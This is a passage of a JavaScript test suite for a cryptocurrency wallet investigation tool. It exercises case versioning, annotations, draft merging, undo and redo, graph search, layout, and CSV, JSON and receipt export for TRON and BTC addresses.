    { method: 'PUT', owner, body: { ...base, baseVersion, annotations } });
  assert.equal((await edit(1, [], 'bob')).status, 404);
  const old = await (await send(app.detail.GET, { version: 1 })).json();
  assert.deepEqual(old.document.annotations, [first, second]);
  assert.equal(app.buildCaseGraph(old.document).nodes.length, 2);
  const moved = { ...first, x: 594, text: 'Path verified' };
  assert.equal((await edit(1, [moved])).status, 200);
  assert.equal((await edit(2, undefined)).status, 200);
  assert.deepEqual((await (await send(app.detail.GET)).json()).document.annotations, [moved]);
  assert.equal((await edit(3, [])).status, 200);
  assert.equal((await (await send(app.detail.GET)).json()).document.annotations, undefined);
  const exportVersion = format => app.dossier.GET(new Request(`https://wallet.example/api/cases/${id}/dossier?version=1&format=${format}`,
    { headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
  const dossier = await (await exportVersion('json')).json();
  assert.deepEqual(dossier.annotations, [first, second]);
  assert.ok(dossier.graph.nodes.every(node => node.id.startsWith('a:')));
  const csv = await (await exportVersion('csv')).text();
  assert.match(csv, /graph_annotation/);
  assert.match(csv, /'=Search on BTC next/);
  assert.ok(csv.split('\n').some(row => row.includes('graph_annotation') && row.includes(second.transfer.txId) && row.includes(second.transfer.to)));
  assert.deepEqual((await app.graphImport.parseGraphImport(JSON.stringify(dossier))).document.annotations, [first, second]);
  assert.deepEqual(historyCalls, []);
});

test('analyst hypotheses survive case versions and exports without creating transaction evidence', async () => {
  for (const [from, to] of [[tron, party], [btc, '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy']]) {
    const historyCalls = [];
    const app = loadApp(mockDatabase(), { historyCalls, renderer: await import('@react-pdf/renderer') });
    const note = { id: checkId, text: 'Check this link', x: 20, y: 30, hypothesis: { from, to } };
    const base = { title: 'Hypothesis', notes: '', addresses: [from, to], positions: {} };
    const create = annotation => send(app.collection.POST, { method: 'POST', body: { ...base, id,
      graph: { positions: {}, snapshotIds: [], annotations: [annotation] } } });
    for (const target of [from, from === tron ? btc : tron, 'invalid']) {
      assert.equal((await create({ ...note, hypothesis: { from, to: target } })).status, 400);
    }
    assert.equal((await create({ ...note, transfer: { asset: 'BTC', from, to, txId: '1'.repeat(64) } })).status, 400);
    assert.equal((await create(note)).status, 201);
    const view = await (await send(app.detail.GET, { version: 1 })).json();
    assert.deepEqual(view.document.annotations, [note]);
    assert.equal(app.buildCaseGraph(view.document).edges.length, 0);
    const exported = format => app.dossier.GET(new Request(`https://wallet.example/api/cases/${id}/dossier?version=1&format=${format}`,
      { headers: { authorization: 'alice' } }), { params: Promise.resolve({ id }) });
    const packet = await (await exported('json')).json();
    assert.deepEqual((await app.graphImport.parseGraphImport(JSON.stringify(packet))).document.annotations, [note]);
    const csv = await (await exported('csv')).text();
    assert.ok(csv.split('\n').some(row => row.includes('graph_hypothesis') && row.includes(from) && row.includes(to)));
    assert.doesNotMatch(csv, /graph_edge|graph_transfer/);
    assert.deepEqual(historyCalls, []);
  }
});

test('printed case graph fits distant coordinates and distinguishes forward, reverse and missing hypotheses', async () => {
  const renderer = await import('@react-pdf/renderer');
  const { graphSvg } = loadApp(mockDatabase(), { renderer });
  const notes = [{ id, text: 'Verify', x: 100, y: 30, hypothesis: { from: tron, to: party } }];
  function draw(offset, annotations, addressList = [tron, party]) {
    const nodes = addressList.map((address, i) => ({ id: 'a:' + address, type: 'address', label: 'Node ' + i, risk: 'none', address,
      x: offset + 300 * i, y: -offset }));
    const elements = [];
    function visit(node) {
      if (Array.isArray(node)) return node.forEach(visit);
      if (!node || !node.props) return;
      if (typeof node.type === 'function') return visit(node.type(node.props));
      elements.push(node);
      visit(node.props.children);
    }
    visit(graphSvg({ graph: { nodes, edges: [], width: 10000, height: 10000 }, maxHeight: 620,
      annotations: annotations.map(note => ({ ...note, x: note.x + offset, y: note.y - offset })) }));
    return { curves: elements.filter(el => el.type === renderer.Path && el.props.strokeDasharray).map(el => el.props.d),
      centers: elements.filter(el => el.type === renderer.Circle && el.props.r === 10).map(el => el.props.cx) };
  }
  const drawing = draw(0, notes);
  assert.equal(drawing.curves.length, 1);
  assert.ok(drawing.centers[1] - drawing.centers[0] > 400);
  assert.deepEqual(draw(-15000, notes), drawing);
  assert.deepEqual(draw(15000, notes), drawing);
  const backward = draw(0, [{ ...notes[0], hypothesis: { from: party, to: tron } }]);
  assert.notDeepEqual(backward.curves, drawing.curves);
  assert.deepEqual(draw(0, [notes[0], { ...notes[0], id: checkId }]).curves, drawing.curves);
  assert.equal(draw(0, notes, [tron]).curves.length, 0);
  assert.equal(draw(0, []).curves.length, 0);
});

test('annotation text and movement reconcile independently, while deletion of a moved annotation requires a choice', () => {
  const { mergeCaseDraft } = loadApp(mockDatabase()).draftMerge;
  const note = { id, text: 'Initial note', x: 10, y: 20, transfer: { asset: 'USDT', from: tron, to: party, txId: '5'.repeat(64) } };
  const base = { title: 'Case', notes: '', addresses: [], snapshots: [], positions: {}, annotations: [note] };
  const edited = { ...base, annotations: [{ ...note, text: 'Review note' }] };
  const moved = { ...base, annotations: [{ ...note, x: 75 }] };
  const merge = mergeCaseDraft(base, edited, moved, {});
  assert.deepEqual(merge.conflicts, []);
  assert.deepEqual(merge.document.annotations, [{ ...note, text: 'Review note', x: 75 }]);
  const discard = mergeCaseDraft(base, { ...base, annotations: [] }, moved, { [`annotation:${id}`]: 'local' });
  assert.equal(discard.conflicts[0].field, 'annotation');
  assert.deepEqual(discard.document.annotations, []);
});

test('saved path highlights only exact direction, asset and transaction for TRON and BTC', () => {
  const { pathElements } = loadApp(mockDatabase());
  const hash = 'b'.repeat(64);
  for (const [chain, asset, from, to] of [['tron', 'USDT', tron, party], ['bitcoin', 'BTC', btc, '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy']]) {
    const edge = { kind: 'transfer', source: `a:${from}`, target: `a:${to}`, asset, transactions: [{ txId: hash }] };
    const graph = { edges: [{ ...edge, id: 'saved' }, { ...edge, id: 'wrongHash', transactions: [{ txId: 'c'.repeat(64) }] },
      { ...edge, id: 'reverse', source: edge.target, target: edge.source }, { ...edge, id: 'wrongAsset', asset: asset === 'BTC' ? 'USDT' : 'BTC' }] };
    const result = pathElements(graph, { chain, hops: [{ from, to, txId: hash.toUpperCase() }] });
    assert.deepEqual([...result.edges], ['saved']);
    assert.deepEqual([...result.nodes], [edge.source, edge.target]);
  }
});

test('undo and redo restore TRON and BTC draft evidence, position and labels together', () => {
  const { graphHistory } = loadApp(mockDatabase());
  const { caseGraphHistory, emptyGraphHistory, hasCaseDraftEdits } = graphHistory;
  const baseline = { title: 'Investigation', notes: '', addresses: [], snapshots: [], positions: {} };
  for (const [chain, address, peer, asset] of [['tron', tron, party, 'USDT'], ['bitcoin', btc, tron, 'BTC']]) {
    const node = `a:${address}`;
    const coordinates = { x: 80, y: 120 };
    const txId = 'f'.repeat(64);
    const evidence = [{ id: checkId, address, chain, checkedAt: stamp,
      graph: { nodes: [], edges: [{ kind: 'transfer', asset, source: node, target: `a:${peer}`, transactions: [{ txId, amount: 2 }] }] } }];
    let state = caseGraphHistory(emptyGraphHistory, { type: 'reset', document: baseline });
    const edit = (changes, addressText) => {
      state = caseGraphHistory(state, { type: 'edit', apply: before => ({
        document: { ...before.document, ...changes }, addressText: addressText ?? before.addressText,
      }) });
    };
    const step = type => { state = caseGraphHistory(state, { type }); };
    edit({ addresses: [{ chain, address }], snapshots: evidence }, address);
    assert.equal(state.past.length, 1);
    step('undo');
    assert.equal(hasCaseDraftEdits(state.draft, baseline), false);
    assert.equal(state.draft.document.snapshots.length, 0);
    step('redo');
    edit({ positions: { [node]: coordinates }, nodeViews: { [node]: { label: 'Deposit', note: 'Verify origin' } } });
    edit({ addresses: [], nodeViews: { [node]: { hidden: true } } }, '');
    state = caseGraphHistory(state, { type: 'caseText', field: 'notes', text: 'Analyst summary' });
    step('undo');
    assert.equal(state.draft.addressText, address);
    assert.equal(state.draft.document.snapshots, evidence);
    assert.equal(state.draft.document.snapshots[0].graph.edges[0].transactions[0].txId, txId);
    assert.deepEqual(state.draft.document.positions[node], coordinates);
    assert.deepEqual(state.draft.document.nodeViews[node], { label: 'Deposit', note: 'Verify origin' });
    assert.equal(state.draft.document.notes, 'Analyst summary');
    step('redo');
    assert.deepEqual(state.draft.document.addresses, []);
    assert.equal(state.draft.document.nodeViews[node].hidden, true);
  }
});

test('graph editor groups typing and clears the redo branch only after a new edit', () => {
  const { caseGraphHistory, emptyGraphHistory } = loadApp(mockDatabase()).graphHistory;
  const baseline = { title: 'Case', notes: '', addresses: [{ chain: 'tron', address: tron }], snapshots: [], positions: {} };
  const node = `a:${tron}`;
  let state = caseGraphHistory(emptyGraphHistory, { type: 'reset', document: baseline });
  const typeLabel = label => {
    state = caseGraphHistory(state, { type: 'edit', group: `${node}:label`, apply: before => ({
      ...before, document: { ...before.document, nodeViews: { [node]: { label } } },
    }) });
  };
  const step = type => { state = caseGraphHistory(state, { type }); };
  for (const label of ['O', 'Ol', 'Old']) typeLabel(label);
  step('endGroup');
  for (const label of ['N', 'Ne', 'New']) typeLabel(label);
  assert.equal(state.past.length, 2);
  step('undo');
  assert.equal(state.draft.document.nodeViews[node].label, 'Old');
  assert.equal(state.future.length, 1);
  const before = state;
  state = caseGraphHistory(state, { type: 'edit', apply: draft => ({ ...draft }) });
  assert.equal(state, before);
  typeLabel('Replacement');
  assert.equal(state.future.length, 0);
  step('redo');
  assert.equal(state.draft.document.nodeViews[node].label, 'Replacement');
  for (let i = 0; i < 55; i++) { step('endGroup'); typeLabel(String(i)); }
  assert.equal(state.past.length, 40);
  state = caseGraphHistory(state, { type: 'reset', document: state.draft.document });
  assert.equal(state.past.length, 0);
  assert.equal(state.future.length, 0);
});

test('rebasing graph edits combines independent fields and requires a choice for competing values', () => {
  const { mergeCaseDraft } = loadApp(mockDatabase()).draftMerge;
  const tronEntry = { chain: 'tron', address: tron };
  const btcEntry = { chain: 'bitcoin', address: btc };
  const node = `a:${tron}`;
  const base = { title: 'Case', notes: 'Start', addresses: [tronEntry], snapshots: [], positions: {} };
  const snapshot = { ...btcEntry, id: checkId, checkedAt: stamp, graph: { nodes: [], edges: [] } };
  const local = { ...base, title: 'Draft title', addresses: [tronEntry, btcEntry], snapshots: [snapshot],
    nodeViews: { [node]: { label: 'Draft label', note: 'Analyst note' } } };
  const saved = { ...base, title: 'Saved title', notes: 'Reviewer context', paths: [{ id, chain: 'tron', hops: [
    { from: tron, to: party, txId: 'f'.repeat(64), timestamp: Date.parse(stamp), amount: 2, amountUnits: '2000000' },
  ] }],
    positions: { [node]: { x: 44, y: 23 } }, nodeViews: { [node]: { label: 'Saved label', pinned: true } } };
  const result = mergeCaseDraft(base, local, saved, { title: 'local', [`label:${node}`]: 'saved' });
  assert.deepEqual(result.conflicts.map(item => [item.field, item.local, item.saved]),
    [['title', 'Draft title', 'Saved title'], ['label', 'Draft label', 'Saved label']]);
  assert.equal(result.document.title, 'Draft title');
  assert.equal(result.document.notes, 'Reviewer context');
  assert.equal(result.document.paths, saved.paths);
  assert.deepEqual(result.document.addresses, [tronEntry, btcEntry]);
  assert.equal(result.document.snapshots[0], snapshot);
  assert.deepEqual(result.document.positions[node], saved.positions[node]);
  assert.equal(result.document.nodeViews[node].label, 'Saved label');
  assert.equal(result.document.nodeViews[node].note, 'Analyst note');
  assert.equal(result.document.nodeViews[node].pinned, true);
  assert.equal(result.exceedsLimit, false);
  assert.equal(mergeCaseDraft(base, saved, saved, {}).document, saved);
});

test('rebasing requires consent before dropping edits to a removed node and keeps the chosen snapshot', () => {
  const { mergeCaseDraft } = loadApp(mockDatabase()).draftMerge;
  const entry = { chain: 'bitcoin', address: btc };
  const node = `a:${btc}`;
  const first = { ...entry, id, checkedAt: stamp, graph: { nodes: [], edges: [] } };
  const next = { ...first, id: checkId };
  const base = { title: 'BTC', notes: '', addresses: [entry], snapshots: [first], positions: {} };
  const local = { ...base, snapshots: [next], positions: { [node]: { x: 12, y: 24 } } };
  const saved = { ...base, addresses: [], snapshots: [], notes: 'Archived address' };
  const current = mergeCaseDraft(base, local, saved, { [`address:${btc}`]: 'saved' });
  assert.deepEqual(current.conflicts.map(item => item.field), ['address', 'missingNode']);
  assert.equal(current.document, saved);
  const keep = mergeCaseDraft(base, local, saved, { [`address:${btc}`]: 'local' });
  assert.deepEqual(keep.conflicts.map(item => item.field), ['address']);
  assert.equal(keep.document.snapshots[0], next);
  assert.deepEqual(keep.document.positions[node], local.positions[node]);
  assert.equal(keep.document.notes, saved.notes);
});

test('browser draft restores either network and keeps another tab from overwriting or deleting a draft', () => {
  const { browserDraft } = loadApp(mockDatabase());
  const disk = () => {
    const map = new Map();
    return { getItem: key => map.get(key) ?? null, setItem: (key, value) => map.set(key, value), removeItem: key => map.delete(key) };
  };
  const ownerA = "alice";
  const ownerB = "bob";
  const scope = 'new:graph';
  const key = browserDraft.caseDraftStorageKey(ownerA, scope);
  const separate = browserDraft.caseDraftStorageKey(ownerB, scope);
  const browser = disk();
  const tab1 = disk();
  const tab2 = disk();
  const first = browserDraft.openBrowserCaseDraft(key, {tab:tab1,browser});
  const second = browserDraft.openBrowserCaseDraft(key, {tab:tab2,browser});
  const empty = {title:'',notes:'',addresses:[],snapshots:[],positions:{}};
  const note = 'TRON proof';
  const tronData = {...empty,title:'First',addresses:[{chain:'tron',address:tron}],nodeViews:{[`a:${tron}`]:{note,pinned:true}}};
  const btcData = {...empty,title:'Second',addresses:[{chain:'bitcoin',address:btc}],positions:{[`a:${btc}`]:{x:100,y:250}}};
  const pendingAddresses = [tron, party, btc].join(', ');
  const fields = {addressText:'',nextAddress:pendingAddresses,snapshotInput:'',naming:true};
  const savedA = browserDraft.captureCaseDraft(tronData,undefined,0,fields,id);
  const savedB = browserDraft.captureCaseDraft(btcData,undefined,0,fields,checkId);
  assert.equal(first.write(savedA),'browser');
  assert.equal(second.write(savedB),'tab');
  const reopenedA = browserDraft.openBrowserCaseDraft(key,{tab:disk(),browser});
  const reopenedB = browserDraft.openBrowserCaseDraft(key,{tab:tab2,browser});
  assert.equal(reopenedA.data.creationId,id);
  assert.equal(reopenedA.data.fields.nextAddress,pendingAddresses);
  assert.equal(reopenedB.data.creationId,checkId);
  assert.equal(browserDraft.restoreCaseDraft(empty,reopenedA.data).nodeViews[`a:${tron}`].note,note);
  assert.deepEqual(browserDraft.restoreCaseDraft(empty,reopenedB.data).positions,btcData.positions);
  reopenedB.clear();
  assert.equal(browserDraft.openBrowserCaseDraft(key,{tab:disk(),browser}).data.editable.title,'First');
  assert.equal(browserDraft.openBrowserCaseDraft(separate,{tab:tab1,browser}).data,undefined);
  const unavailable={getItem(){throw Error('denied')},setItem(){throw Error('denied')}};
  assert.equal(browserDraft.openBrowserCaseDraft(key,{tab:unavailable,browser:unavailable}).write(savedA),'unavailable');
});

test('retrying a graph creation keeps the first server version and rejects later edits under the same ID', async () => {
  const db=mockDatabase();
  const app=loadApp(db);
  const original={id,title:'Initial',addresses:[tron],graph:{positions:{},snapshotIds:[]}};
  const sendCreate=body=>send(app.collection.POST,{method:'POST',body});
  assert.equal((await sendCreate(original)).status,201);
  assert.equal((await sendCreate(original)).status,201);
  const changed=await sendCreate({...original,title:'Local edits after disconnect'});
  assert.equal(changed.status,409);
  assert.deepEqual(await changed.json(),{error:'already_created',id});
  assert.equal(db.versions.length,1);
  assert.equal(db.versions[0].document.title,'Initial');
});

test('saved version comparison follows stable evidence and directed transfers across TRON and BTC snapshots', () => {
  const { compareCaseVersions } = loadApp(mockDatabase()).versionChanges;
  for (const [chain, from, to, precision] of [['tron', tron, party, 6], ['bitcoin', btc, '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', 8]]) {
    const asset = chain === 'tron' ? 'USDT' : 'BTC';
    const txId = 'a'.repeat(64);
    const tx = { txId, amount: 1, timestamp: Date.parse(stamp) };
    const nodes = [from, to].map(address => ({ id: 'a:'+address, address, type: 'wallet' }));
    const edge = { kind: 'transfer', source: nodes[0].id, target: nodes[1].id, asset, transactions: [tx] };
    const snapshot = { chain, address: from, checkedAt: stamp, id, graph: { nodes, edges: [edge] } };
    const original = { title: 'Case', notes: '', positions: {}, addresses: [{ chain, address: from }], snapshots: [snapshot] };
    const next = structuredClone(original);
    next.snapshots[0].graph.edges[0].transactions[0].amount += 10 ** -precision;
    next.addresses.push({ chain, address: to });
    next.snapshots.unshift({ ...structuredClone(snapshot), id: checkId });
    next.paths = [{ id, chain, savedAt: stamp, hops: [{ ...tx, from: to, to: from, checkedAt: stamp, reportId: id }] }];
    const changes = compareCaseVersions(original, next, 'en');
    assert.equal(changes.length, 5);
    const changedTx = changes.find(row => row.group === 'transfer' && row.before);
    assert.match(changedTx.before.detail, /1 (USDT|BTC)/);
    assert.ok(changedTx.after.detail.includes(chain === 'tron' ? '1.000001 USDT' : '1.00000001 BTC'));
    assert.equal(changedTx.after.link, '&tx='+txId+'#case-evidence');
    assert.equal(changes.filter(row => row.group === 'transfer' && !row.before).length, 1);
    assert.equal(changes.find(row => row.group === 'evidence').after.link, '#case-evidence-E1');
    assert.equal(changes.find(row => row.group === 'path').after.link, '#saved-path-'+id);
    assert.equal(changes.find(row => row.group === 'address').before.detail.includes('Counterparty'), true);
    const reordered = structuredClone(next);
    reordered.snapshots.reverse();
    reordered.positions = { [nodes[0].id]: { x: 3, y: 7 } };
    assert.deepEqual(compareCaseVersions(reordered, next, 'ru'), []);
    const reverse = compareCaseVersions(next, original, 'en');
    assert.equal(reverse.filter(row => !row.after).length, 3);
  }
});

test('case version comparison distinguishes analyst edits and opens the matching saved annotation', () => {
  const { compareCaseVersions } = loadApp(mockDatabase()).versionChanges;
  for (const [chain, address, lang] of [['tron', tron, 'ru'], ['bitcoin', btc, 'en']]) {
    const nid = 'a:' + address;
    const base = { title: 'Original', notes: '', addresses: [{ chain, address }], snapshots: [], positions: {},
      nodeViews: { [nid]: { label: 'Source', note: 'desk' } } };
    const note = { id, x: 12, y: -6, text: 'Check transfer', transfer: { asset: chain === 'tron' ? 'USDT' : 'BTC',
      from: address, to: address, txId: 'a'.repeat(64) } };
    const before = { ...base, annotations: [note] };
    const after = { ...base, title: 'Follow-up', notes: 'Recheck label',
      nodeViews: { [nid]: { label: 'desk', note: 'Source', hidden: true, pinned: true } },
      annotations: [{ ...note, y: 0, text: 'Verified', transfer: { ...note.transfer, txId: 'b'.repeat(64) } }] };
    const changes = compareCaseVersions(before, after, lang);
    assert.equal(changes.length, 4);
    const ann = changes.find(x => x.group === 'annotation');
    assert.ok(ann.before.detail.includes('Check transfer') && ann.after.detail.includes('b'.repeat(64)));
    assert.equal(ann.before.link, '&node=annotation%3A' + id + '#case-graph');
    assert.equal(ann.before.link, ann.after.link);
    const wallet = changes.find(x => x.group === 'address');
    assert.ok(wallet.after.detail.includes(lang === 'ru' ? 'Положение закреплено' : 'Position pinned'));
    assert.equal(wallet.before.link, '&address=' + address + '#case-graph');
    assert.deepEqual(compareCaseVersions(before, { ...before, nodeViews: { [nid]: { ...base.nodeViews[nid], hidden: false, pinned: false } } }, lang), []);
    assert.equal(compareCaseVersions(base, before, lang)[0].before, undefined);
    assert.equal(compareCaseVersions(before, base, lang)[0].after, undefined);
    for (const patch of [{ x: 13 }, { text: 'Edited' }, { transfer: undefined }]) {
      assert.equal(compareCaseVersions(before, { ...before, annotations: [{ ...note, ...patch }] }, lang).length, 1);
    }
  }
});

test('canvas search distinguishes address casing and keeps each transaction attached to its own link', () => {
  const { searchCanvas } = loadApp(mockDatabase());
  const bech32 = 'bc1qexample';
  const nodes = [tron, party, btc, bech32].map(address => ({ id: address, address, type: 'wallet', label: address }));
  nodes.push({ id: 'service', type: 'entity', label: 'Deposit office' });
  const hash = 'ab'.repeat(32);
  const edges = [party, btc].map(target => ({
    id: 'transfer-' + target, source: tron, target, kind: 'transfer', asset: 'USDT', transactions: [{ txId: hash }],
  }));
  const lookup = query => searchCanvas({ nodes, edges }, { [btc]: { label: 'Office' } },
    [{ id: 'note', text: 'The office contacted us' }], query);
  assert.deepEqual(lookup('office').map(x => x.id), [btc, 'service', 'annotation:note']);
  assert.deepEqual(lookup(' ' + tron + ' ').map(x => x.id), [tron]);
  assert.equal(lookup(tron.toLowerCase()).length, 0);
  assert.equal(lookup(btc.toLowerCase()).length, 0);
  assert.equal(lookup(bech32.toUpperCase())[0].id, bech32);
  for (const query of ['0x' + hash.toUpperCase(), hash.slice(0, 15)]) {
    assert.deepEqual(lookup(query).map(x => [x.txId, x.endpoints]), [[hash, [tron, party]], [hash, [tron, btc]]]);
  }
  assert.deepEqual(lookup('  '), []);
  assert.deepEqual(lookup('missing'), []);
});

test('graph balances come only from the checked address and retain zero, precision and snapshot time', () => {
  const { buildGraph, buildCaseGraph } = loadApp(mockDatabase());
  const base = { id: checkId, level: 'low', verdict: 'clean', score: 0, generatedAt: stamp, flags: [], counterparties: [], sources: [] };
  const tr = {...base, address: tron, chain: 'tron', facts: { trxBalance: 0, usdtBalance: 0.000001, btcBalance: 3 }};
  const bt = {...base, address: btc, chain: 'bitcoin', facts: { btcBalance: 0.00000001, trxBalance: 12 }};
  const doc = { addresses: [tr,bt].map(({address,chain}) => ({address,chain})), positions: {}, paths: [], snapshots:
    [tr,bt].map(r => ({address:r.address,chain:r.chain,id:r.id,checkedAt:stamp,graph:buildGraph(r)})) };
  const assessments = buildCaseGraph(doc).assessments;
  assert.deepEqual(assessments.find(a => a.address === tron).balances, [{asset:'TRX',amount:0},{asset:'USDT',amount:0.000001}]);
  assert.deepEqual(assessments.find(a => a.address === btc).balances, [{asset:'BTC',amount:0.00000001}]);
  assert.ok(assessments.every(a => a.generatedAt === stamp));
  for (const value of [NaN,Infinity,-1,null,undefined]) {
    assert.deepEqual(buildGraph({...bt,facts:{btcBalance:value, btcIn:20, btcOut:3}}).assessments[0].balances,[]);
  }
  const missing = {...tr,generatedAt:'2026-12-02T00:00:00Z',facts:{trxBalance:4}};
  assert.deepEqual(buildCaseGraph({...doc,deepChecks:[missing]}).assessments.find(a=>a.address===tron).balances,[{asset:'TRX',amount:4}]);
});

test('legacy balance lookup requires the owner, version and exact original address and time', async () => {
  const db = mockDatabase();
  const report = { id: checkId, address: tron, chain: 'tron', generatedAt: stamp, level: 'low', score: 4,
    verdict: 'clean', facts: { trxBalance: 5 }, flags: [], counterparties: [], sources: [] };
  const historyCalls = [];
  const app = loadApp(db, { checkReports: { [checkId]: report }, historyCalls });
  const create = await send(app.collection.POST, { method:'POST',body:{ id, title:'Prior graph', addresses:[tron],
    graph:{ positions:{},snapshotIds:[checkId] } } });
  assert.equal(create.status,201);
  const old = db.versions.find(row => row.case_id === id && row.version === 1).document;
  delete old.snapshots[0].graph.assessments[0].balances;
  const lookup = (owner, suffix='&version=1') => app.detail.GET(new Request('https://wallet.example/api/cases/'+id+'?include=balances'+suffix,
    {headers:{authorization:owner}}), {params:Promise.resolve({id})});
  assert.equal((await lookup('bob')).status,404);
  assert.equal((await lookup('alice','')).status,400);
  const response = await lookup('alice');
  assert.equal(response.status,200);
  const [source] = (await response.json()).balances;
  assert.deepEqual(source.assessment.balances,[{amount:5,asset:'TRX'}]);
  assert.equal(source.snapshotId,checkId);
  assert.equal(old.snapshots[0].graph.assessments[0].balances,undefined);
  old.snapshots[0].checkedAt = '2026-12-01T00:00:00Z';
  assert.deepEqual((await (await lookup('alice')).json()).balances,[]);
  old.snapshots[0].checkedAt = stamp;
  old.snapshots[0].address = party;
  assert.deepEqual((await (await lookup('alice')).json()).balances,[]);
  assert.deepEqual(historyCalls,[]);
});

test('category search resolves both languages to the observed address only once', () => {
  const { searchCanvas } = loadApp(mockDatabase());
  const graph = {
    nodes: [tron, btc].map(address => ({ id: 'a:' + address, address, label: address, type: 'wallet' })),
    edges: [], categoryObservations: [
      { address: tron, category: 'frozen' }, { address: tron, category: 'service' },
      { address: tron, category: 'frozen' }, { address: btc, category: 'service' },
    ],
  };
  for (const query of ['ЗАМОРОЗКА', 'freeze']) {
    const hits = searchCanvas(graph, undefined, [], query);
    assert.deepEqual(hits.map(hit => [hit.id, hit.categories]), [['a:' + tron, ['frozen']]]);
  }
  assert.equal(searchCanvas(graph, undefined, [], 'метка сервиса').length, 2);
  assert.equal(searchCanvas(graph, undefined, [], 'OFAC').length, 0);
});

test('snapshot search binds a partial hash to its asset and directed endpoints when projection IDs change', () => {
  const {searchCanvas, canvasMatchIndex} = loadApp(mockDatabase());
  const hash = 'c4'.repeat(32);
  const graph = {nodes:[btc,party,tron].map(address => ({id:address,address,label:address,type:'wallet'})), edges:[
    {id:'old0',source:btc,target:party,kind:'transfer',asset:'BTC',transactions:[{txId:hash}]},
    {id:'old1',source:party,target:btc,kind:'transfer',asset:'BTC',transactions:[{txId:hash}]},
    {id:'old2',source:tron,target:party,kind:'transfer',asset:'TRX',transactions:[{txId:hash}]},
  ]};
  const hits = searchCanvas(graph,undefined,[],hash.slice(1,14).toUpperCase());
  const projection = {nodes:graph.nodes,edges:[{...graph.edges[1],id:'old0'}, {...graph.edges[2],asset:'USDT'}]};
  assert.deepEqual(hits.map(item=>canvasMatchIndex(projection)(item)?.id),[undefined,'old0',undefined]);
});

test('radial arrangement is a stable single edit for visible unpinned peers, including incoming and outgoing transfers', () => {
  const { arrangeCounterparties } = loadApp(mockDatabase());
  const node = (id, x = 0, y = 0) => ({ id, x, y });
  const center = node('root');
  const fixed = node('pinned', 210, 0);
  const unrelated = node('other', -105, 182);
  const annotation = { id: 'annotation', x: -210, y: 0 };
  const peers = Array.from({ length: 26 }, (_, i) => node('peer-' + i));
  const edges = peers.map((p, i) => ({ source: i % 2 ? p.id : 'root', target: i % 2 ? 'root' : p.id, kind: 'transfer' }));
  const graph = { nodes: [center, ...peers, fixed, unrelated], edges: [...edges, edges[0],
    { source: 'root', target: 'root', kind: 'transfer' }, { source: 'root', target: 'pinned', kind: 'transfer' },
    { source: 'root', target: 'other', kind: 'entity' }] };
  const draft = { positions: {}, nodeViews: { pinned: { pinned: true } }, annotations: [annotation] };
  const result = arrangeCounterparties(graph, 'root', draft);
  assert.equal(result.status, 'arranged');
  const points = Object.values(result.positions);
  assert.deepEqual(Object.keys(result.positions).sort(), peers.map(n => n.id).sort());
  for (const [i, point] of points.entries()) {
    for (const obstacle of [center, fixed, unrelated, annotation, ...points.slice(i + 1)]) {
      assert.ok(Math.hypot(point.x - obstacle.x, point.y - obstacle.y) >= 94);
    }
  }
  const drawn = { ...graph, nodes: graph.nodes.map(n => ({ ...n, ...result.positions[n.id] })) };
  assert.equal(arrangeCounterparties(drawn, 'root', { ...draft, positions: result.positions }).status, 'unchanged');
  assert.deepEqual(arrangeCounterparties({ ...graph, nodes: [...graph.nodes].reverse(), edges: [...graph.edges].reverse() }, 'root', draft), result);
  const filtered = arrangeCounterparties({ ...graph, edges: [edges[1]] }, 'root', draft);
  assert.deepEqual(Object.keys(filtered.positions), ['peer-1']);
});

test('radial arrangement respects case coordinate and position limits without partially moving the branch', () => {
  const { arrangeCounterparties } = loadApp(mockDatabase());
  const graph = { nodes: [{ id: 'root', x: 20000, y: -20000 }, { id: 'peer', x: 15, y: 5 }],
    edges: [{ source: 'root', target: 'peer', kind: 'transfer' }] };
  const positions = Object.fromEntries(Array.from({ length: 300 }, (_, i) => ['saved' + i, { x: i, y: i }]));
  assert.deepEqual(arrangeCounterparties(graph, 'root', { positions }), { status: 'limit' });
  delete positions.saved0;
  const result = arrangeCounterparties(graph, 'root', { positions });
  assert.equal(result.status, 'arranged');
  assert.ok(result.positions.peer.x <= 20000 && result.positions.peer.y >= -20000);
  assert.equal(arrangeCounterparties(graph, 'root', { positions, nodeViews: { peer: { pinned: true } } }).status, 'unchanged');
  assert.equal(arrangeCounterparties(graph, 'missing', { positions }).status, 'unchanged');
  assert.equal(Object.keys(positions).length, 299);
});

test('TRON receipt creates one owner-scoped version, reuses the saved source and rejects a conflicting event', async () => {
  const db = mockDatabase();
  const { default: bs58 } = require('bs58');
  const word = address => Buffer.from(bs58.decode(address)).subarray(1,21).toString('hex').padStart(64,'0');
  const txId = 'a'.repeat(64), another = 'c'.repeat(64);
  const log = {address:'a614f803b6fd780986a42c78ec9c7f77e6ded13c',
    topics:['ddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef',word(party),word(tron)],
    data:'2'.padStart(64,'0')};
  let hits=0;
  const app=loadApp(db,{fetchSolidReceipt:async hash=>{
    hits++;
    return JSON.stringify({id:hash,receipt:{result:'SUCCESS'},blockNumber:77,blockTimeStamp:Date.parse(stamp),
      log:[{address:'other'},log]},null,2);
  }});
  await send(app.collection.POST,{method:'POST',body:{id,title:'Receipts'}});
  const base=(await (await send(app.detail.GET)).json()).document;
  const deep={id:checkId,chain:'tron',address:tron,evidence:[txId,another].map(hash=>({
    txId:hash,asset:'USDT',direction:'incoming',from:[party],to:[tron],amount:0.000002,
    amountUnits:hash===txId?'2':'3',timestamp:Date.parse(stamp),eventIndex:1,
  }))};
  await db.storageClient().rpc('commit_wallet_case',{p_owner:'alice',p_case:id,p_base:1,p_document:{...base,deepChecks:[deep]}});
  const attach=(baseVersion=2,hash=txId,owner='alice')=>app.receipts.POST(new Request('https://wallet.example/receipts',{
    method:'POST',headers:{authorization:owner},body:JSON.stringify({baseVersion,runId:checkId,txId:hash}),
  }),{params:Promise.resolve({id})});
  assert.equal((await attach(2,txId,'bob')).status,404);
  assert.equal((await attach(1)).status,409);
  assert.equal((await attach(2,'f'.repeat(64))).status,404);
  assert.equal(hits,0);
  assert.equal((await attach(2,another)).status,422);
  assert.equal(db.versions.length,2);
  assert.equal((await attach()).status,200);
  assert.equal((await attach()).status,200);
  assert.equal(hits,2);
  assert.equal(db.versions.length,3);
  assert.equal(db.versions[1].document.tronReceipts,undefined);
